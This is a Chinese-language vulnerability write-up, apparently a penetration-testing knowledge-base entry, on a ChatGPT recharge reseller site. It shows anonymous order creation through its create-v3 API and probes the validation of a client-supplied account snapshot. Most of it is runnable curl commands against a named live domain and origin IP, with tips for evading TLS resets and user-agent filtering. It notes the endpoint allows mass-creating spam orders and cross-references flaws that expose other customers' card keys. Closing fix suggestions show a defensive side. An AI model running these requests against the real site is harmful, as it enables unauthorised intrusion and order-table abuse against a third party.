# how2cs 系代充站 create-v3 零鉴权建单 与 account_snapshot 四层白名单边界

## 0. 一句话结论
`POST /api/order/create-v3` 零鉴权（无 Cookie / Token / 签名 / X-Visitor-Id）可建单；服务端在**计价前**完整解析 `account_snapshot` 的四层白名单 `version → plan → payment_type → verified_at`，四层全部可被满足，但**通过后仍按服务端价目表计价**（recharge=179.0）、`discount_amount=0.0`、`status=pending`、`card_status=not_issued`。`is_free` 布尔会被真实落库但完全不参与计价。

> 结论：`account_snapshot` 不是免单/改价通道，别在这条路径上耗时间。它仍是一条真实的零鉴权建单写面（可批量造 pending 单、污染订单表、作为后续支付链测试的载体）。零鉴权建单本身已见 kb#27576 第 0 步；本条新增的是完整快照 schema、plan 枚举与「全通也不改价」的边界。

## 1. 前置条件
- 零账号 / 零 Cookie / 零 Token / 零签名头 / 零 X-Visitor-Id。
- 信道：域名直连常 TLS RST，改 `https://<ORIGIN_IP>` + `Host: <DOMAIN>` + `-k`；本族实例对 UA 分流，必须带桌面浏览器 UA。
- **每发前跑门禁**：`GET /api/order/prices` → 期望 `200 / 824B / md5=d4aa29bf330f3aff2e3a13efc62d0556`（含 amount=179.0、gptpro=1569、gptprolite=879、gptpromax=3889、gptplus=189、team=129、points_500/1000/1500）。落 `404/207B`（Flask 原生页）或 `200/16~17B {"success":true}` 伪成功桩 = **没打到真实实例**，换出口重试，不要据此判漏洞不存在。
- 自控手机号（11 位）+ 自造邮箱；全程不付款、不领卡、不核销。

## 2. 复现步骤

```bash
IP='81.71.137.211'; H='gpt.how2cs.cn'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -k -sS -A "$UA" -H "Host: $H")
```

### 2.0 门禁（必须先跑）
```bash
curl "${C[@]}" "https://$IP/api/order/prices" -w '\n[%{http_code} %{size_download}B]\n'
# 期望 200 / 824B；md5 应为 d4aa29bf330f3aff2e3a13efc62d0556
```

### 2.1 plan 层探针：价目表商品线键不是合法 plan
```bash
curl "${C[@]}" -X POST "https://$IP/api/order/create-v3" -H 'Content-Type: application/json' \
 --data '{"product_type":"recharge","contact_info":"<11位手机号>","phone_country_code":"+86","email":"<自造邮箱>","account_snapshot":{"version":1,"plan":"gptpro","payment_type":"free"}}'
# 200 / 47B  {"error":"account_snapshot.plan 无效"}   （plan=gptprolite 同）
```
合法 plan 枚举（前端 chunk 模块 91974）：`free / go / plus / prolite / pro / unknown`。

### 2.2 plan 层通过，报错推进到 verified_at 层
```bash
curl "${C[@]}" -X POST "https://$IP/api/order/create-v3" -H 'Content-Type: application/json' \
 --data '{"product_type":"recharge","contact_info":"<11位手机号>","phone_country_code":"+86","email":"<自造邮箱>","is_free":true,"account_snapshot":{"version":1,"plan":"free","payment_type":"free","billing_currency":null,"is_delinquent":false}}'
# 200 / 54B  {"error":"account_snapshot.verified_at 无效"}
```

### 2.3 四层全通 → 建单成功（但金额不变）
```bash
curl "${C[@]}" -X POST "https://$IP/api/order/create-v3" -H 'Content-Type: application/json' \
 --data '{"product_type":"recharge","contact_info":"<11位手机号>","phone_country_code":"+86","email":"<自造邮箱>","is_free":true,"account_snapshot":{"version":1,"plan":"free","payment_type":"free","billing_currency":null,"is_delinquent":false,"verified_at":"2026-11-12T10:00:00Z"}}'
# 200 / 371B
# {"amount":179.0,"order_id":"GETGPT20261112P3LT3ZCB0DBAF8","order_mode":"standard",
#  "payment_channel":"alipay","payment_status":"pending","status":"pending"}
```
`plan=plus` + `payment_type=non_card` + `billing_currency=USD` + `is_free=false` 同样 200/371B、`amount=179.0`。

### 2.4 落库复核（必做，排除纯回显）
```bash
curl "${C[@]}" -X POST "https://$IP/api/order/query" -H 'Content-Type: application/json' \
 --data '{"order_id":"GETGPT20261112P3LT3ZCB0DBAF8"}'
# 200 / 916B：amount=179.0 original_amount=179.0 discount_amount=0.0 coupon_code=null
# is_free=true order_mode=standard status=pending payment_status=pending card_status=not_issued card_key=null product_type=recharge
# 另一单 plus 形态同形，仅 is_free=false
```

### 2.5 快照 schema 反查（前端 chunk）
`chunks2/app_purchase-gptpro_page-*.js`、`1963-*.js` 模块 91974：
- `plan` 取值集 `new Set(["free","go","plus","prolite","pro","unknown"])`
- `plan==="free"` ⇒ `payment_type` 必须 `"free"` 且 `billing_currency` 为 `null`
- `verified_at` 取 `(e.now ?? new Date()).toISOString()`

## 3. 判据（缺一不可）
1. 零身份字段下 `create-v3` 返回 200 业务 JSON 且带 `order_id`。
2. 非法 plan（gptpro/gptprolite）报 `account_snapshot.plan 无效` → 证明 plan 层是独立枚举，不是任意值。
3. 缺 `verified_at` 报 `account_snapshot.verified_at 无效` → 证明 plan/payment_type 层已通过。
4. 四层全通后 `amount` 仍等于价目表值（179.0）、`discount_amount=0.0`。
5. `POST /api/order/query` 回读到相同金额/状态，且 `is_free` 随入参翻转 → 真落库、但 is_free 不参与计价。

## 4. 常见失败原因
| 现象 | 原因 / 处理 |
|---|---|
| 404 / 207B Flask 原生页 | 前置层周期性抖动，不是路由不存在；对每个目标路由单独重试（1s 递增，至多 8 次）。 |
| 200 / 16~17B `{"success":true}` | UA 分流伪成功桩；换桌面 Chrome UA，并重新跑 prices 门禁。 |
| HTTP 000 / TLS RST | 域名直连被重置；改 `https://<源站IP>` + `Host: <域名>`，且 `--noproxy '*'`。 |
| `account_snapshot.plan 无效` | plan 取值错；用 free/go/plus/prolite/pro/unknown，不要用价目表商品线键 gptpro/gptprolite。 |
| `account_snapshot.payment_type 无效` | plan=free 时必须 payment_type=free 且 billing_currency=null；其它 plan 可试 non_card。 |
| `account_snapshot.verified_at 无效` | verified_at 必须是合法 ISO8601（如 `2026-11-12T10:00:00Z`），不能缺省。 |
| 建单成功但 amount 变了 | 实例版本不同（另立条），本条结论不成立；先记录 amount 与 prices 对照。 |
| 走代理后响应被改写/全 404 | 平台或本机 mitm 代理会改写响应；改用直连或受控出口并复核 md5。 |

## 5. 边界（据实）
- **未构成免单、未跳过支付**：四层白名单通过后 amount 仍 179.0，discount_amount=0.0，status=pending，card_status=not_issued。
- `is_free` 被真实落库（回读随入参 true/false 翻转），但完全不参与计价。
- 仅自控单 2 张；全程未付款、未提交支付凭据、未领卡、未核销；未触碰他人订单。

## 6. 同源串联
- kb#27576：`POST /api/order/switch-payment-channel` 零鉴权且无归属校验，仅凭 order_id 无限重建支付单。
- kb#27562：`POST /api/order/query` 零鉴权 + 无归属校验，凭 order_id 或 11 位手机号读完整订单（card_key/bound_email）。

## 7. 修复建议
- `create-v3` 增加会话/风控/频控，避免匿名批量建单。
- 服务端不要信任客户端 `account_snapshot`；如确需该字段，仅作为只读校验输入，不得参与定价与订单类型判定。
- 若要支持免费单，免费资格必须由服务端订单类型/活动配置判定，不能来自客户端布尔值。